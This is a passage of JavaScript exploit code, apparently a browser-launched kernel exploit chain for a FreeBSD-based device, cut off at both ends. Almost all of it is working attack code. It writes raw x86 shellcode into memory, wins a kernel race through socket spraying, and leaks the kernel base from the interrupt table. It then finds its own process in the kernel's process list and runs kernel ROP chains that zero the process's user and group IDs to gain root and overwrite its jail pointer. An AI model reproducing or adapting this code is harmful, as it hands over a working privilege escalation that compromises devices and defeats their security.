                  for(var mk=1; mk<=64; mk++){ if(mk===2 || mk===7 || mk===16) continue;
                    var ha=BigInt(mk)*0x100000000n;
                    RW.write64(rig2.F,0n);
                    wBuildCalls(rig2,[{num:477,args:[ha,0x4000n,7n,0x1002n,-1n,0n],save:rig2.F}],0n,0n,rig2.F+0x30n,0);
                    await rig2.rpc("fire",s2Lo,s2Hi);
                    var hrv=RW.read64(rig2.F);
                    if(hrv!==ha){ highOk=false; highMap.push(mk+":BAD:0x"+hrv.toString(16)); }
                    else {
                      var hb=new Array(48).fill(0); put64b(hb,0x08,SAFE_OPS); put32b(hb,0x24,3); put32b(hb,0x28,1);
                      await wrChunk(ha,hb);
                      var hv8=await rdLow(ha+8n,1), hv24=await rdLow(ha+0x24n,2);
                      if(((hv8[0]>>>0)!==0x7000) || ((hv24[0]>>>0)!==3) || ((hv24[1]>>>0)!==1)){ highOk=false; highMap.push(mk+":VBAD:0x"+(hv8[0]>>>0).toString(16)+"/"+(hv24[0]>>>0).toString(16)+"/"+(hv24[1]>>>0).toString(16)); }
                      else highMap.push(mk+":OK");
                    }
                  }
                  plog("X1408S-HIMAP", highMap.join("|"));
                  if(!highOk){ plog("X1408S-ABORT","himap"); return; }

                  var DA=PAD+0x900n;
                  var sub1Setup=function(){ RW.write32(A1,1); RW.write16(A1+8n,0xa5a5); RW.write64(A1+0x10n,0n); RW.write64(A1+0x18n,0n); RW.write64(A1+0x20n,0n); RW.write64(A1+0x28n,0n); };
                  var sub0Orig=function(){ RW.write32(A1,0); RW.write64(A1+8n,0n); RW.write64(A1+0x10n,0n); RW.write64(A1+0x18n,0n); RW.write64(A1+0x20n,MBUF); RW.write64(A1+0x28n,0n); };
                  var parkRigs=[];
                  for(var ep=0; ep<parkWorkers.length; ep++){
                    var eb=PAD+0x1100n+BigInt(ep)*0x60n;
                    parkRigs.push({rig:parkWorkers[ep].rig, sLo:parkWorkers[ep].sLo, sHi:parkWorkers[ep].sHi, a0:eb, da:eb+0x20n, flg:eb+0x58n});
                  }
                  plog("X1408S-PARKS","n="+parkRigs.length);
                  
                  var wr64only=async function(addr,val){ await rig1.rpc("writeU32", Number(addr&0xffffffffn), Number((addr>>32n)&0xffffffffn), [Number(val&0xffffffffn), Number((val>>32n)&0xffffffffn)]); };
                  var sh=[
                    0x49,0x8b,0x40,0x08,
                    0x48,0x8b,0x40,0x48,
                    0x48,0x8b,0x00,
                    0x48,0xc7,0x40,0x08,0,0,0,0,
                    0x48,0xc7,0x40,0x10,0,0,0,0,
                    0xb9,0x82,0x00,0x00,0xc0,
                    0x0f,0x32,
                    0x48,0xc1,0xe2,0x20,
                    0x48,0x09,0xd0
                  ];
                  sh.push(0x49,0xbb);
                  for(var mbi=0; mbi<8; mbi++) sh.push(Number((MB>>BigInt(8*mbi))&0xffn));
                  sh.push(0x49,0x89,0x03,
                    0x48,0x2d,0xc0,0x01,0x00,0x00,
                    0x49,0x89,0x43,0x08,
                    0x49,0xc7,0x43,0x20,0x37,0x13,0x00,0x00,
                    0x31,0xc0,
                    0xc3);
                  for(var shOff=0; shOff<sh.length; shOff+=48){
                    var shPart=sh.slice(shOff,shOff+48); while(shPart.length<48) shPart.push(0);
                    await wrChunk(SHELL_UC+BigInt(shOff),shPart);
                  }
                  await wrChunk(NOOP_UC,[0x31,0xc0,0xc3]);
                  await wr64only(P+8n,F);
                  await wr64only(F+0x18n,SHELL_UC);
                  for(var mbz=0; mbz<0x30; mbz+=8) RW.write64(MB+BigInt(mbz),0n);
                  var SADDR=RBUF+0x7d0n, logFd=-1n;
                  RW.write8(SADDR,16); RW.write8(SADDR+1n,2); RW.write8(SADDR+2n,0x00); RW.write8(SADDR+3n,0x01);
                  RW.write8(SADDR+4n,127); RW.write8(SADDR+5n,0); RW.write8(SADDR+6n,0); RW.write8(SADDR+7n,1);
                  doSys(97,2n,1n,0n,0n,0n,pg398++);
                  logFd=RW.read64(SCR);
                  doSys(98,logFd,SADDR,16n,0n,0n,pg398++);
                  var rawConn=RW.read64(SCR);
                  plog("X1408S-LOGSOCK","fd=0x"+logFd.toString(16)+" rv=0x"+rawConn.toString(16));
                  
;
                  await wr64only(P, P+0x800n);
                  await wr64only(P+0x20n, 0x1357246800000002n);
                  await wr64only(P+0x28n, 0x100000n);
                  await wr64only(P+0x800n, 0x0000567800000000n);
                  await wr64only(P+0x808n, 0n);
                  plog("X1408S-SETUP","fake-file/fake-socket P patched for fd3 hijack");
                  var doRace=async function(idR,extraCalls,postCalls,waitMs,delayCalls,preCalls){
                    RW.write64(A0,BigInt(idR)<<32n); RW.write64(A0+8n,0n); RW.write64(A0+0x10n,0n);
                    zR(DA,0x30); RW.write32(DA,1); RW.write32(DA+4n,idR);
                    var pn=parkRigs.length;
                    for(var pi=0; pi<pn; pi++){
                      var pr=parkRigs[pi];
                      var pid=0x60 + pi;
                      RW.write64(pr.a0,BigInt(pid)<<32n); RW.write64(pr.a0+8n,0n); RW.write64(pr.a0+0x10n,0n);
                      zR(pr.da,0x30); RW.write32(pr.da,1); RW.write32(pr.da+4n,pid);
                      RW.write32(pr.flg,0); RW.write32(pr.flg+4n,0);
                      wBuildCalls(pr.rig,[{num:54,args:[fd398,cmdDce,pr.a0],save:pr.rig.F},{num:54,args:[3n,0x20000000n,0n]}],0n,0n,pr.rig.F+0x30n,0);
                    }
                    sub1Setup();
                    wBuildCalls(rig1,[{num:54,args:[fd398,0xc0308203n,A1],save:rig1.F},{num:999,args:[],save:rig1.F+0x38n}],FLG2,0n,rig1.F+0x30n,0);
                    for(var zz=0; zz<0x40; zz+=8) RW.write64(rig2.F+BigInt(zz),0);
                    var c2=[];
                    if(preCalls){ for(var pp=0;pp<preCalls.length;pp++) c2.push(preCalls[pp]); }
                    c2.push({num:54,args:[fd398,cmdDce,DA],save:rig2.F});
                    for(var pd=0; pd<pn; pd++){
                      c2.push({num:54,args:[fd398,cmdDce,parkRigs[pd].da],save:(pd===0?rig2.F+0x18n:0n)});
                    }
                    for(var ei=0;ei<extraCalls.length;ei++) c2.push(extraCalls[ei]);
                    if(postCalls){ for(var pq=0;pq<postCalls.length;pq++) c2.push(postCalls[pq]); }
                    wBuildCalls(rig2,c2,FLGW,0n,rig2.F+0x30n,delayCalls);
                    RW.write32(FLG2,0); RW.write32(FLGW,0);
                    var tH0=Date.now();
                    var wHold=rig1.rpc("fire",s1Lo,s1Hi);
                    var dl=Date.now()+1000;
                    while((RW.read32(FLG2)>>>0)!==1 && Date.now()<dl){}
                    busyWait(0.4);
                    var pfires=[];
                    for(var fi=0; fi<pn; fi++){
                      RW.write64(parkRigs[fi].rig.F,0xdeadbeefn);
                      pfires.push(parkRigs[fi].rig.rpc("fire",parkRigs[fi].sLo,parkRigs[fi].sHi));
                    }
                    var yEnd=Date.now()+12, yN=0;
                    while(Date.now()<yEnd && yN<240){
                      doSys(331,0n,0n,0n,0n,0n,pg398++); yN++;
                    }
                    var t2s=Date.now();
                    var w2p=rig2.rpc("fire",s2Lo,s2Hi);
                    var dl2=Date.now()+1000;
                    while((RW.read32(FLGW)>>>0)!==1 && Date.now()<dl2){}
                    var tC0=Date.now();
                    doSys(54,fd398,cmdDce,A0,0n,0n,22);
                    var dtC=Date.now()-tC0;
                    var rvCre=RW.read64(SCR);
                    var a8v=RW.read64(A0+8n), a10v=RW.read64(A0+0x10n);
                    var allP=true;
                    var w2Ms=Date.now()-t2s;
                    var rvHold=RW.read64(rig1.F), rvHold2=0n, rvDel=RW.read64(rig2.F), rvDel2=RW.read64(rig2.F+0x18n), rvCre2=(parkRigs.length?RW.read64(parkRigs[0].rig.F):0n);
                    var epH=RW.read64(rig1.F+0x38n), evH=-1;
                    if(epH>0x1000n && epH<0x800000000000n){ try{ evH=RW.read32(epH); }catch(e){ evH=-2; } }
                    return {pAll:allP,rvHold:rvHold,rvHold2:rvHold2,rvDel:rvDel,rvCre:rvCre,a8:a8v,a10:a10v,w2to:false,hto:false,holdMs:Date.now()-tH0,dtC:dtC,evH:evH,w2Ms:w2Ms,w2wms:-1,hwms:-1,rvDel2:rvDel2,rvCre2:rvCre2};
                  };
                  var idc=0x21, win=false;
                  for(var att=0; att<1 && !win; att++){
                    var bound=128n;
                    if(att===1){
                      var rb=await runErr(rig2,s2Lo,s2Hi,"sub0_recreate",0xc0308203n,sub0Orig,1800);
                      plog("X1408S-SUB0R","dt="+rb.dt+" rv=0x"+rb.rv.toString(16)+" to="+(rb.timeout?1:0));
                      if(rb.rv!==0n){ plog("X1408S-STOP","recreate failed"); break; }
                    }
                    var last=127n;
                    plog("X1408S-PREFILL","skip bound=128 n=0 last=127");
                    var fillLast=0n, fillAdd=0, fillAbort=false;
                    for(var ff=0; ff<80; ff++){
                      doSys(97,28n,2n,0n,0n,0n,pg398++);
                      var fsfd=RW.read64(SCR);
                      if(!(fsfd>=0n && fsfd<0x1000n)){ fillAbort=true; break; }
                      if(fsfd>=128n){ fillAbort=true; break; }
                      sprayFds.push(fsfd); sprayCalls.push({num:105,args:[fsfd,41n,51n,RBUF,2040n]});
                      fillAdd++; fillLast=fsfd;
                      if(fsfd>=127n) break;
                    }
                    if(fillAbort || sprayCalls.length<48){ plog("X1408S-ABORT","fill last=0x"+fillLast.toString(16)+" n="+sprayCalls.length); return; }
                    var delayC=0;
                    var preCalls=sprayCalls.slice(0,1);
                    var raceCalls=[];
                    for(var dm=1; dm<18; dm++) raceCalls.push(sprayCalls[dm]);
                    for(var sc=0; sc<0; sc++) raceCalls.push({num:41,args:[fd398]});
                    raceCalls.push({num:41,args:[fd398],save:rig2.F+0x08n});
                    for(var sw=18; sw<115; sw++) raceCalls.push(sprayCalls[sw]);
                    var TS=PAD+0xf00n;
                    RW.write64(TS,0n); RW.write64(TS+8n,1000000n);
                    var postCalls=[];
                    for(var cyc=0; cyc<24; cyc++){
                      postCalls.push({num:240,args:[TS,0n]});
                      for(var pj=0; pj<16; pj++) postCalls.push({num:20,args:[]});
                    }
                    postCalls.push({num:999,args:[],save:rig2.F+0x10n});
                    var rf=await doRace(idc++,raceCalls,postCalls,0.1,delayC,preCalls);
                    var acCanRetry=false, acAtt=0;
                    try{ acAtt=parseInt(sessionStorage.getItem("x1408s_try")||"0",10)||0; acCanRetry=true; }catch(e){}
                    var qBig=function(x){ return (typeof x==="bigint")?x:BigInt(x||0); };
                    var qDoSysCode=function(code,num,a0,a1,a2,a3,a4){
                      var off=SYSOFF[num]; if(off===undefined) return "NOOFF";
                      var stub=mp+BigInt(off);
                      a0=qBig(a0); a1=qBig(a1); a2=qBig(a2); a3=qBig(a3); a4=qBig(a4);
                      var ch=[bse+0xf7adn,a0,bse+0xbe855n,a1,bse+0x181b00n,a2,bse+0x13e4bn,a3,bse+0x1761991n,a4,bse+0x2ec83n,stub,bse+0x82n,bse+0x181b00n,SCR,bse+0x4826c9n,bse+0x13e4bn];
                      putChain(ch); ctx1.measureText(String.fromCharCode(Number(code))); return "ok";
                    };
                    var qWrite64Code=function(code,addr,val){
                      addr=qBig(addr); val=qBig(val);
                      var chain=[bse+0x2ec83n,addr,bse+0x13e4bn,val,bse+0x7f65n,bse+0x13e4bn,bse+0x2b1b02en,bse+0xf7adn,Bbig+0xf0n,bse+0x2ec83n,Bbig+0x180n,bse+0xc97433n,bse+0x5f54n,bse+0x9c133n];
                      for(var ci3=0; ci3<chain.length; ci3++) dv.setBigUint64(0x280+ci3*8, chain[ci3], true);
                      ctx1.measureText(String.fromCharCode(Number(code)));
                    };
                    var expectPid=BigInt(ourPid>>>0);
                    var puaCodes=[0xE000,0xE141,0xE2FF,0xE37E,0xE480,0xE5AA,0xE6F0,0xE7FE];
                    var puaLog=[];
                    for(var pi=0; pi<puaCodes.length; pi++){ RW.write64(SCR,0n); qDoSysCode(puaCodes[pi],20,0n,0n,0n,0n,0n); puaLog.push((RW.read64(SCR)===expectPid)?1:0); }
                    var puaGood=0; for(var pj=0; pj<puaLog.length; pj++) puaGood+=puaLog[pj];
                    var qMode=(puaGood===puaCodes.length)?1:0, fbLog=[], qGoodHi=[];
                    if(qMode===0){
                      var fbCodes=[0x1642,0x1742,0x1942,0x1A42,0x1B42,0x1C42,0x1D42,0x1E42];
                      var fbHi=[22,23,25,26,27,28,29,30];
                      for(var fi=0; fi<fbCodes.length; fi++){
                        RW.write64(SCR,0n); qDoSysCode(fbCodes[fi],20,0n,0n,0n,0n,0n);
                        var okfb=(RW.read64(SCR)===expectPid); fbLog.push(okfb?1:0); if(okfb) qGoodHi.push(fbHi[fi]);
                      }
                      if(qGoodHi.length>0) qMode=2;
                    }
                    var qUsed={}; for(var ui=0; ui<puaCodes.length; ui++) qUsed[puaCodes[ui]]=1;
                    var qCodeIdx=0;
                    var qNextCode=function(){
                      if(qMode===1){
                        while(true){
                          var j=qCodeIdx++ % 6400;
                          var hi=0xE0+Math.floor(j/256), lo=j%256, code=(hi<<8)|lo;
                          if(!qUsed[code]){ qUsed[code]=1; return code; }
                        }
                      }
                      var idx=qCodeIdx++;
                      if(qMode===2){ var hi2=qGoodHi[Math.floor(idx/61)%qGoodHi.length]; var lo2=0x42+(idx%61); return (hi2<<8)|lo2; }
                      return 0xE900|(idx%256);
                    };
                    var qDoSys=function(num,a0,a1,a2,a3,a4){ return qDoSysCode(qNextCode(),num,a0,a1,a2,a3,a4); };
                    var qWrite64=function(addr,val){ qWrite64Code(qNextCode(),addr,val); };
                    
                    var qHex=function(v){ return (v===null||v===undefined)?"null":"0x"+BigInt(v).toString(16); };
                    ;
                    if(qMode===0){ ; ; return; }
                    var qOutV=RBUF+0x40n, qOutL=RBUF+0x08n;
                    ;
                    RW.write64(qOutL,4n); RW.write64(qOutV,0n);
                    qDoSys(118,3n,0xffffn,0x1008n,qOutV,qOutL);
                    var qgs=RW.read64(SCR), qgv=RW.read32(qOutV)>>>0, qgl=RW.read32(qOutL)>>>0;
                    ;
                    if(qgs===0n && (qgv&0xffff)===0x5678){
                      ;
                      try{ sessionStorage.removeItem("x1408s_try"); }catch(e){}
                      var qReadWord=function(a){
                        var wopts=[[0x1008n,4n],[0x1011n,0x6cn],[0x1012n,0x68n],[0x1013n,0x6an]];
                        for(var wi=0; wi<wopts.length; wi++){
                          qWrite64(P, a - wopts[wi][1]);
                          RW.write64(qOutL,4n); RW.write64(qOutV,0n);
                          qDoSys(118,3n,0xffffn,wopts[wi][0],qOutV,qOutL);
                          if(RW.read64(SCR)===0n) return Number(RW.read32(qOutV)&0xffff);
                        }
                        return -1;
                      };
                      var qReadDword=function(addr){
                        var opts=[[0x1001n,0x248n],[0x1002n,0x150n],[0x1003n,0x260n],[0x1004n,0x168n]];
                        for(var oi=0; oi<opts.length; oi++){
                          var opt=opts[oi][0], off=opts[oi][1];
                          qWrite64(P, addr - off);
                          RW.write64(qOutL,4n); RW.write64(qOutV,0n);
                          qDoSys(118,3n,0xffffn,opt,qOutV,qOutL);
                          if(RW.read64(SCR)===0n) return BigInt(RW.read32(qOutV)>>>0);
                        }
                        var lo=qReadWord(addr); if(lo<0) return null;
                        var hi=qReadWord(addr+2n); if(hi<0) return null;
                        return BigInt(lo)|(BigInt(hi)<<16n);
                      };
                      var idt0=qReadDword(0xffffff8000001a00n);
                      var idt6=qReadDword(0xffffff8000001a06n);
                      if(idt0===null||idt6===null){ ; }
                      else {
                        var lo=Number(idt0&0xffffn), mid=Number(idt6&0xffffn);
                        var handler=0xffffffff00000000n|(BigInt(mid)<<16n)|BigInt(lo);
                        var base=0n, guess=((handler-0x1c2760n)>>12n)<<12n;
                        var mchk0=qReadDword(guess+0x002BE2B0n), mchk4=qReadDword(guess+0x002BE2B4n);
                        if(mchk0===0xe5894855n) base=guess;
                        if(base===0n){
                          for(var d=-32; d<=32 && base===0n; d++){
                            if(d===0) continue;
                            var g2=guess+BigInt(d)*0x1000n;
                            if(g2<0xffffffff80000000n) continue;
                            var c0=qReadDword(g2+0x002BE2B0n);
                            if(c0===0xe5894855n){ base=g2; break; }
                          }
                        }
                        ;
                        if(base!==0n){
                          var gPivot=base+0x002BEAD3n;
                          (async function(){
                            var gPopRsp=base+0x155C20n, gDoreti=base+0x1C4160n;
                            var P0=0x4000n, F0=0x4200n, T=0x6040n, SK=0x5ff8n, S2=0x8000n;
                            var regs=["rbx","rbp","r12","r13","r14","r15"];
                            var tslot={rbx:0x38n,rbp:0x40n,r12:0x58n,r13:0x60n,r14:0x68n,r15:0x70n};
                            var hits={rbx:[],rbp:[],r12:[],r13:[],r14:[],r15:[]};
                            var cands={
                              rbx:[0xea47,0x7571,0x5d51,0x1d3fd,0x7402,0x22660,0x12acc,0x1e9a0],
                              r12:[0x2a9b8,0x7297,0x990f,0x227b9,0x108a7,0xb4107,0xde17],
                              r13:[0x11a65,0xcbd69,0x8226,0x8af3,0x11d0f,0x1f63a,0x1f7d6,0x2257f,0x29f06,0x9fabf],
                              r14:[0x7fd2,0xd6ed,0x82d9,0xb7a2,0x5e81,0x8cc5,0xc394,0xcf4f],
                              r15:[0x7984,0xccf7,0x10c34,0x124e4,0x150ff,0x6f15,0x1428f,0xac6f,0xbc9f]
                            };
                            var badHard=[], scanErr="", ignoreRbp=false;
                            try{
                              RW.setWindow(bse);
                              var bOff=Number(bse-RW.base);
                              var U8=new Uint8Array(srcView.buffer, bOff, 0x3ad0460);
                              var parseSafe=function(idx,pre,valreg){
                                var j=idx+pre, extra=0, steps=0, clob=0;
                                while(steps<16 && j<0x3ad0460-1){
                                  var bb=U8[j];
                                  if(bb===0xc3) return {extra:extra,clob:clob};
                                  if(bb===0x90){ j++; steps++; continue; }
                                  if(bb>=0x58 && bb<=0x5f){
                                    if(bb===0x5c) return null;
                                    if(valreg==="rax" && (bb===0x58 || bb===0x5a)) return null;
                                    if(valreg==="rcx" && (bb===0x58 || bb===0x59)) return null;
                                    extra++;
                                    if(bb===0x5b) clob|=1; else if(bb===0x5d) clob|=2;
                                    j++; steps++; continue;
                                  }
                                  if(bb===0x41){
                                    var b1=U8[j+1];
                                    if(b1>=0x58 && b1<=0x5b){
                                      if(valreg==="rax" && b1===0x58) return null;
                                      if(valreg==="rcx" && b1===0x59) return null;
                                      extra++; j+=2; steps++; continue;
                                    }
                                    if(b1>=0x5c && b1<=0x5f){ clob|=1<<(b1-0x5c+2); extra++; j+=2; steps++; continue; }
                                    return null;
                                  }
                                  if(bb===0x48 && U8[j+1]===0x83 && U8[j+2]===0xc4){
                                    var imm=U8[j+3]; if((imm&7)!==0) return null;
                                    extra+=imm>>3; j+=4; steps++; continue;
                                  }
                                  return null;
                                }
                                return null;
                              };
                              var checkToRax=function(reg,rva){
                                if(rva<0 || rva+4>=0x3ad0460) return null;
                                var b0=U8[rva], b1=U8[rva+1], b2=U8[rva+2];
                                var rex=(reg==="rbx")?0x48:0x4c, low=(reg==="rbx")?3:(reg==="r12"?4:(reg==="r13"?5:(reg==="r14"?6:7)));
                                var pre=0;
                                if(b0===rex && b1===0x89 && b2===(0xc0|(low<<3)|0)) pre=3;
                                else if(reg==="rbx" && b0===0x53 && b1===0x58) pre=2;
                                else if(reg!=="rbx" && b0===0x41 && b1===(0x54+(low-4)) && b2===0x58) pre=3;
                                if(!pre) return null;
                                var tr=parseSafe(rva,pre,"rax");
                                if(!tr) return null;
                                return {kind:"to_rax",base:"",disp:0,extra:tr.extra,clob:tr.clob,rva:rva};
                              };
                              var hregs=["rbx","r12","r13","r14","r15"];
                              for(var hri=0; hri<hregs.length; hri++){
                                var hreg=hregs[hri], arr=cands[hreg];
                                for(var ci=0; ci<arr.length && hits[hreg].length<4; ci++){
                                  var vh=checkToRax(hreg,arr[ci]);
                                  if(vh) hits[hreg].push(vh);
                                }
                                if(hits[hreg].length===0) badHard.push(hreg);
                              }
                              U8=null;
                            }catch(e){ scanErr=String(e); }
                            ignoreRbp=true;
                            var hlog="fb="+ignoreRbp+" bad="+badHard.join(",")+" err="+scanErr+" ";
                            for(var lr=0; lr<regs.length; lr++){ var rg2=regs[lr], hs=hits[rg2], tmp=""; for(var hi3=0; hi3<hs.length; hi3++){ tmp+=hs[hi3].kind+"@"+hs[hi3].rva.toString(16)+"/e"+hs[hi3].extra+"/c"+hs[hi3].clob+","; } hlog+=rg2+":["+tmp+"] "; }
                            ;
                            var orderChosen=[];
                            var dfs=function(saved){
                              if(saved===63) return true;
                              for(var dri=0; dri<6; dri++){
                                if(saved & (1<<dri)) continue;
                                var drn=regs[dri], hh=hits[drn];
                                for(var dhi=0; dhi<hh.length; dhi++){
                                  var hh1=hh[dhi];
                                  if((hh1.clob & ~(saved | (1<<dri)))!==0) continue;
                                  orderChosen.push({reg:drn,ri:dri,hit:hh1});
                                  if(dfs(saved|(1<<dri))) return true;
                                  orderChosen.pop();
                                }
                                if(hh.length===0) return false;
                              }
                              return false;
                            };
                            var initMask=ignoreRbp?2:0;
                            var planned=dfs(initMask);
                            var olog=(planned?"ORDER_OK ":"ORDER_FAIL ")+"initMask="+initMask+" ";
                            for(var oi=0; oi<orderChosen.length; oi++){ var oc=orderChosen[oi]; olog+=oc.reg+":"+oc.hit.kind+(oc.hit.base?"_"+oc.hit.base:"")+"@0x"+oc.hit.rva.toString(16)+"d"+oc.hit.disp+"e"+oc.hit.extra+"c"+oc.hit.clob+" "; }
                            ;
                            var kvOk=false;
                            if(planned){
                              var kvPop4=qReadDword(gPopRsp+4n), kvPop8=qReadDword(gPopRsp+8n);
                              var kvDor0=qReadDword(gDoreti), kvDor4=qReadDword(gDoreti+4n);
                              ;
                              kvOk=(kvPop4===0x5d5f415en && (kvPop8&0xffn)===0xc3n && kvDor0===0x8c24848en && kvDor4===0x8e000000n);
                            }
                            if(planned && kvOk){
                              var POP_RDI=bse+0xf7adn, POP_RSI=bse+0xbe855n, POP_RCX=bse+0x13e4bn, POP_RDX=bse+0x181b00n, POP_RAX=bse+0x2ec83n, JMPRAX=bse+0x82n, POP_R8G=bse+0x1761991n;
                              var MRDI=bse+0x2b1b02en, G0=bse+0xc97433n, XORG=bse+0x5f54n, JRCX=bse+0x9c133n, MOVW=bse+0x4826c9n, WRG=bse+0x7f65n;
                              var popBase={rax:POP_RAX,rcx:POP_RCX,rdx:POP_RDX,rsi:POP_RSI,rdi:POP_RDI};
                              var stub=mp+0x1700n;
                              var lw=function(addr,val){ qWrite64(addr,val); };
                              var bz0=qReadDword(base+0x2BE1F0n), bz1=qReadDword(base+0x2BE1F4n), bzl=qReadDword(base+0x2BE216n);
                              ;
                              var ucred=0n, procAddr=0n, allp=0n, prison0=0n;
                              if(bz0===0xe5894855n && bz1===0x49fa8949n && bzl===0x31f18948n){
                                var qw=function(a){ var lo=qReadDword(a); if(lo===null) return null; var hi=qReadDword(a+4n); if(hi===null) return null; return (hi<<32n)|lo; };
                                allp=qw(base+0x1B28538n);
                                var cur=allp, ourPidB=BigInt(ourPid>>>0);
                                for(var wi=0; wi<128 && cur!==null && cur!==0n; wi++){
                                  var pid=qReadDword(cur+0xB0n);
                                  if(pid!==null && pid===ourPidB){ procAddr=cur; break; }
                                  var nxt=qw(cur);
                                  if(nxt===null || nxt===0n || nxt===cur) break;
                                  cur=nxt;
                                }
                                if(procAddr!==0n){ ucred=qw(procAddr+0x40n)||0n; prison0=qw(base+0x111FA18n)||0n; }
                                var c0="";
                                if(ucred){ var d0=qReadDword(ucred+4n), d1=qReadDword(ucred+8n), d2=qReadDword(ucred+0x14n), d3=qw(ucred+0x30n); c0="uid="+d0+" ruid="+d1+" rgid="+d2+" prison="+(d3!==null?"0x"+d3.toString(16):"null"); }
                                ;
                              }
                              var gStrcpy=0n, spHit=0;
                              for(var sc=0x418e00; sc<=0x419c00; sc+=8){
                                var sw0=qReadDword(base+BigInt(sc));
                                if(sw0===null || sw0!==0xe5894855n) continue;
                                var sw1=qReadDword(base+BigInt(sc+4));
                                if(sw1===0x89480e8an){ gStrcpy=base+BigInt(sc); spHit=sc; break; }
                              }
                              ;
                              var gPopRdiK=base+0x155C26n, gPopRsiK=base+0x155E89n, gBzeroLoop=base+0x2BE216n, gDoretiK=base+0x1C4160n;
                              var buildFire=function(KCH,label){
                                var SK=0x5ff8n, KS=0x6018n;
                                var T=KS+BigInt(KCH.length*8);
                                var ROP=[];
                                var pushQ=function(v){ ROP.push(BigInt(v)); };
                                for(var sr=0; sr<orderChosen.length; sr++){
                                  var it=orderChosen[sr], g=it.hit, ga=bse+BigInt(g.rva), slot=T+tslot[it.reg];
                                  if(g.kind==="store"){ var baddr=slot-BigInt(g.disp); pushQ(popBase[g.base]); pushQ(baddr); pushQ(ga); for(var d1=0; d1<g.extra; d1++) pushQ(0n); }
                                  else if(g.kind==="to_rax"){ pushQ(POP_RDX); pushQ(slot); pushQ(ga); for(var d2=0; d2<g.extra; d2++) pushQ(0n); pushQ(MOVW); }
                                  else { pushQ(POP_RAX); pushQ(slot); pushQ(ga); for(var d3=0; d3<g.extra; d3++) pushQ(0n); pushQ(WRG); }
                                }
                                pushQ(POP_RDI); pushQ(3n); pushQ(POP_RSI); pushQ(0xC0040000n); pushQ(POP_RDX); pushQ(RBUF); pushQ(POP_RCX); pushQ(0n); pushQ(POP_R8G); pushQ(0n); pushQ(POP_RAX); pushQ(stub); pushQ(JMPRAX);
                                var contAddr=S2+BigInt(ROP.length*8);
                                pushQ(POP_RDX); pushQ(SCR); pushQ(MOVW); pushQ(POP_RCX); pushQ(MRDI); pushQ(POP_RDI); pushQ(Bbig+0xf0n); pushQ(POP_RAX); pushQ(Bbig+0x180n); pushQ(G0); pushQ(XORG); pushQ(JRCX);
                                for(var qi2=0; qi2<ROP.length; qi2++){ lw(S2+BigInt(qi2*8),ROP[qi2]); }
                                for(var zi=0n; zi<0x20n; zi+=8n) lw(SK+zi,0n);
                                for(var kci=0; kci<KCH.length; kci++){ lw(KS+BigInt(kci*8),KCH[kci]); }
                                for(var tz=0n; tz<0x70n; tz+=8n) lw(T+tz,0n);
                                lw(T+0x30n,0x1337c0den);
                                lw(T+0x88n,0x003b003b00000000n);
                                lw(T+0xa8n,mp+0x1700n+12n);
                                lw(T+0xb0n,0x43n); lw(T+0xb8n,0x202n); lw(T+0xc0n,contAddr); lw(T+0xc8n,0x3bn);
                                lw(P0+0x08n,F0); lw(P0+0x10n,0n); lw(P0+0x20n,0x1357246b00000002n); lw(P0+0x28n,0x100000n); lw(P0+0x38n,gPopRsp); lw(P0,0x4141414141414141n);
                                lw(F0+0x18n,gPivot); lw(F0+0x08n,SK);
                                ;
                                dv.setBigUint64(0x280,POP_RDI,true); dv.setBigUint64(0x288,S2,true); dv.setBigUint64(0x290,POP_RCX,true); dv.setBigUint64(0x298,MRDI,true); dv.setBigUint64(0x2a0,JRCX,true);
                                var codeTrig=qNextCode();
                                ctx1.measureText(String.fromCharCode(codeTrig));
                                var mk=RW.read64(SCR);
                                ;
                                return mk;
                              };
                              if(ucred!==0n){
                                var K1=[gPopRdiK, 0x6300n, 0n, gPopRsiK, 0x10n, gBzeroLoop, 0n, gDoretiK];
                                var m1=buildFire(K1,"P1");
                                if(m1===0x1337c0den){
                                  var K2=[
                                    gPopRdiK, ucred+0x04n, 0n, gPopRsiK, 4n, gBzeroLoop, 0n,
                                    gPopRdiK, ucred+0x08n, 0n, gPopRsiK, 4n, gBzeroLoop, 0n,
                                    gPopRdiK, ucred+0x14n, 0n, gPopRsiK, 4n, gBzeroLoop, 0n,
                                    gDoretiK
                                  ];
                                  var m2=buildFire(K2,"P2");
                                  var a1=qReadDword(ucred+4n), a2=qReadDword(ucred+8n), a3=qReadDword(ucred+0x14n);
                                  var lo4=qReadDword(ucred+0x30n), hi4=qReadDword(ucred+0x34n);
                                  var p4=(lo4!==null&&hi4!==null)?((hi4<<32n)|lo4):null;
                                  ;
                                  qDoSys(24,0n,0n,0n,0n,0n);
                                  ;
                                  if(gStrcpy!==0n){
                                    lw(0x6300n,0x0000000044434241n);
                                    lw(0x6308n,0n);
                                    var K3=[gPopRdiK, ucred+0x18n, 0n, gPopRsiK, 0x6300n, gStrcpy, gDoretiK];
                                    var m3=buildFire(K3,"P3");
                                    var tw=qReadDword(ucred+0x18n);
                                    ;
                                  } else { ; }
                                  var fdpP=0n, fdOf=0n;
                                  var rq=function(addr){ var lo=qReadDword(addr), hi=qReadDword(addr+4n); return (lo===null||hi===null)?null:((hi<<32n)|lo); };
                                  var fdpLo=qReadDword(procAddr+0x48n), fdpHi=qReadDword(procAddr+0x4cn);
                                  if(fdpLo!==null && fdpHi!==null){ fdpP=(fdpHi<<32n)|fdpLo; var foLo=qReadDword(fdpP), foHi=qReadDword(fdpP+4n); if(foLo!==null&&foHi!==null) fdOf=(foHi<<32n)|foLo; }
                                  var f0v=fdOf?rq(fdOf):null, f1v=fdOf?rq(fdOf+8n):null, f2v=fdOf?rq(fdOf+16n):null, f3v=fdOf?rq(fdOf+24n):null, flv=fdOf?rq(fdOf+logFd*8n):null;
                                  ;
                                  var fixPtr=(flv!==null&&flv!==0n)?flv:f0v;
                                  if(fdOf!==0n && fixPtr!==null && fixPtr!==0n){
                                    var runs8=function(v){ var out=[]; var i=0; while(i<8){ var b=Number((v>>BigInt(8*i))&0xffn); if(b===0){i++;continue;} var st=i, val=0n, sh=0n; while(i<8){ var bb=Number((v>>BigInt(8*i))&0xffn); if(bb===0) break; val|=BigInt(bb)<<sh; sh+=8n; i++; } out.push([st,val]); } return out; };
                                    var runs=runs8(fixPtr), srcSlot=0, KF=[];
                                    var addFix=function(ta){ KF.push(gPopRdiK, ta, 0n, gPopRsiK, 8n, gBzeroLoop, 0n); for(var ri=0; ri<runs.length; ri++){ var so=0x6300n+BigInt(srcSlot*8); srcSlot++; lw(so, runs[ri][1]); KF.push(gPopRdiK, ta+BigInt(runs[ri][0]), 0n, gPopRsiK, so, gStrcpy); } };
